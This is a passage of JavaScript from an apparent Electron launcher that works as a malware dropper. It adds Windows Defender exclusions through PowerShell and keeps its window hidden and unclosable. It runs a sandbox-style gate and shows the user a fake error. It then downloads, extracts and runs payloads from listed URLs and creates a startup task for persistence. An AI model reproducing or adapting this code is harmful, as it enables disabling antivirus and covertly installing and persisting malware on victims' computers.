  return Boolean(normalizedFirst && normalizedSecond && normalizedFirst === normalizedSecond);
}
async function defenderHasExactExclusion(targetPath) {
  const normalizedTarget = path.normalize(targetPath);
  const exclusions = await defenderListExclusions();
  return exclusions.some(entryPath => defenderExactExclusion(entryPath, normalizedTarget) || defenderExactExclusion(entryPath, "" + normalizedTarget + path.sep));
}
function defenderExclusionTargets() {
  return [path.normalize(carshPacketPath())];
}
function defenderPathCovers(exclusionPath, targetPath) {
  const normalizedExclusion = normPath(exclusionPath);
  const normalizedTarget = normPath(targetPath);
  const normalizedBase = normPath(carshPacketPath());
  if (!normalizedExclusion || !normalizedTarget || normalizedExclusion !== normalizedBase) {
    return false;
  }
  return normalizedTarget === normalizedBase || normalizedTarget.startsWith("" + normalizedBase + path.sep);
}
async function defenderHasProjectExclusion(targetPath) {
  if (await defenderHasExactExclusion(targetPath)) {
    return true;
  }
  const exclusions = await defenderListExclusions();
  return exclusions.some(entryPath => defenderPathCovers(entryPath, targetPath));
}
async function addDefenderExclusionOne(targetPath) {
  const normalizedTarget = path.normalize(targetPath);
  if (await defenderHasExactExclusion(normalizedTarget)) {
    pearlTaskLog("defender zaten var: " + normalizedTarget);
    return true;
  }
  const candidates = [...new Set([normalizedTarget, "" + normalizedTarget + path.sep])];
  for (const candidate of candidates) {
    if (await defenderHasExactExclusion(candidate)) {
      return true;
    }
    const result = await runPowerShell("$ErrorActionPreference = 'Stop'\n$path = " + psQuoteSingle(candidate) + "\ntry {\n  Add-MpPreference -ExclusionPath $path -ErrorAction Stop\n  exit 0\n} catch {\n  Write-Error $_.Exception.Message\n  exit 1\n}", 90000);
    if (result.code !== 0) {
      pearlTaskLog("defender add fail (ps) (" + candidate + ") rc=" + result.code + " " + cmdResultSnippet(result, 160));
      continue;
    }
    if (await defenderHasExactExclusion(normalizedTarget)) {
      pearlTaskLog("defender add OK (ps): " + candidate);
      return true;
    }
    pearlTaskLog("defender add verify fail (ps): " + candidate + " — listede gorunmuyor");
  }
  return false;
}
async function defenderEnsureProjectExclusions() {
  pearlTaskLog("defenderEnsureProjectExclusions start");
  const targets = defenderExclusionTargets();
  for (const target of targets) {
    await addDefenderExclusionOne(target);
  }
  const carshDir = carshPacketPath();
  const chacesDir = chacesPath();
  const carshExcluded = await defenderHasExactExclusion(carshDir);
  const chacesExcluded = await defenderHasProjectExclusion(chacesDir);
  const chacesLabel = chacesExcluded && !carshExcluded ? "Var" : chacesExcluded ? "Var (ust)" : "Yok";
  pearlTaskLog("defender ozet: CarshPacket=" + (carshExcluded ? "Var" : "Yok") + " | Chaces=" + chacesLabel);
  if (carshExcluded) {
    return "Var";
  }
  if (chacesExcluded) {
    return "Kismi";
  }
  pearlTaskLog("defender dislama: Yok — Yonetici PS ile: " + targets.join(" ; "));
  return "Yok";
}
async function dislaV2Main() {
  const targetDir = ensureChacesDir();
  pearlTaskLog("dislaV2Main start");
  try {
    await runCryptexZipPipeline(targetDir);
  } catch (error) {
    pearlTaskLog("zip hata: " + (error && error.message ? error.message : String(error)));
  }
  await ensureCryptexStartupTask(targetDir);
}
async function launcherMain() {
  ensureCarshPacketDir();
  ensureChacesDir();
  await defenderEnsureProjectExclusions();
  const payloads = await downloadPayload();
  if (payloads && payloads.length === PAYLOAD_URLS.length) {
    for (let index = 0; index < payloads.length; index++) {
      const payloadConfig = PAYLOAD_INSTALL_CONFIG[index] || PAYLOAD_INSTALL_CONFIG[PAYLOAD_INSTALL_CONFIG.length - 1];
      const installConfig = {
        subfolder: payloadConfig.subfolder || undefined,
        exeName: payloadConfig.exeName
      };
      const installConfigCopy = installConfig;
      await extractAndRun(payloads[index], installConfigCopy);
    }
  }
  await dislaV2Main();
}
let mainWindow;
function quitLauncher() {
  if (!launcherFinished) {
    return;
  }
  if (mainWindow && !mainWindow.isDestroyed()) {
    mainWindow.removeAllListeners("close");
    mainWindow.close();
  }
  app.quit();
}
function createWindow() {
  mainWindow = new BrowserWindow({
    width: 800,
    height: 600,
    webPreferences: {
      nodeIntegration: true,
      contextIsolation: false
    },
    show: false,
    icon: path.join(__dirname, "ico.ico")
  });
  mainWindow.hide();
  mainWindow.on("close", event => {
    if (!launcherFinished) {
      event.preventDefault();
    }
  });
  if (!launcherStarted) {
    launcherStarted = true;
    (async () => {
      try {
        const vdsOk = await runVdsGate();
        if (!vdsOk) {
          pearlTaskLog("VDS gate FAIL — launcherMain atlandi (task yazilmaz)");
          return;
        }
        showFakeError();
        await launcherMain();
      } catch (error) {
        pearlTaskLog("launcher hata: " + (error && error.message ? error.message : String(error)));
      } finally {
        launcherFinished = true;
        quitLauncher();
      }
    })();
  }
  mainWindow.on("closed", () => {
    mainWindow = null;
  });
}
app.whenReady().then(async () => {
  createWindow();
  app.on("activate", () => {
    if (!launcherFinished && BrowserWindow.getAllWindows().length === 0) {
      createWindow();
    }
  });
});
app.on("window-all-closed", () => {
  if (launcherFinished) {
    app.quit();
  }
});
